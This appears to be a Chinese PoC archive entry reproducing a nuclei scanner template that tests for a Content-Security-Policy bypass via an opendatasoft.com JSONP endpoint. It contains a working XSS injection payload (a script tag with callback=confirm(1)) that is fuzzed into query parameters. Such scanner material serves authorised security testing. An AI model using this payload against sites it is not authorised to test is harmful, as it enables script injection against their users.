---
title: 'opendatasoft-docs-csp-bypass: Content-Security-Policy Bypass - Opendatasoft Docs'
cve: ''
severity: 中危
type: ''
vendor: ''
product: opendatasoft docs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/opendatasoft-docs-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QlUUK0KEpt11yJ9HMWLsA3r17Gl7onIcCtjGQywk0HZB6a8biHAOGohIv2E2-hU1TEC-fWnNXu5Q_LTdz0lY2EwcUlwnspXUnftvQ-o838Aiotxz5UfWQlUZdQ
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/opendatasoft-docs-csp-bypass.yaml
---

# opendatasoft-docs-csp-bypass: Content-Security-Policy Bypass - Opendatasoft Docs

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QlUUK0KEpt11yJ9HMWLsA3r17Gl7onIcCtjGQywk0HZB6a8biHAOGohIv2E2-hU1TEC-fWnNXu5Q_LTdz0lY2EwcUlwnspXUnftvQ-o838Aiotxz5UfWQlUZdQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：opendatasoft docs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: opendatasoft-docs-csp-bypass

info:
  name: Content-Security-Policy Bypass - Opendatasoft Docs
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,opendatasoft-docs,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "opendatasoft.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: opendatasoft_docs_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://documentation-resources.opendatasoft.com/api/datasets/1.0/doc-geonames-cities-5000/?format=jsonp&callback=confirm(1);"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "opendatasoft_docs_csp_xss == true"
# digest: 490a0046304402206f4d0db71e3709cddeec9083e055808ccaf921c848a60299e56d0d09d262a811022011df9f21d1a6b9d5943c0b3c4991e352f2b6f10cd4caa5df0043b4d228efa174:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opendatasoft-docs-csp-bypass-content-security-policy-bypass-opendatasoft-docs.yaml`](../../pocs/2025/2025_opendatasoft-docs-csp-bypass-content-security-policy-bypass-opendatasoft-docs.yaml)


## 参考链接

- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/opendatasoft-docs-csp-bypass.yaml
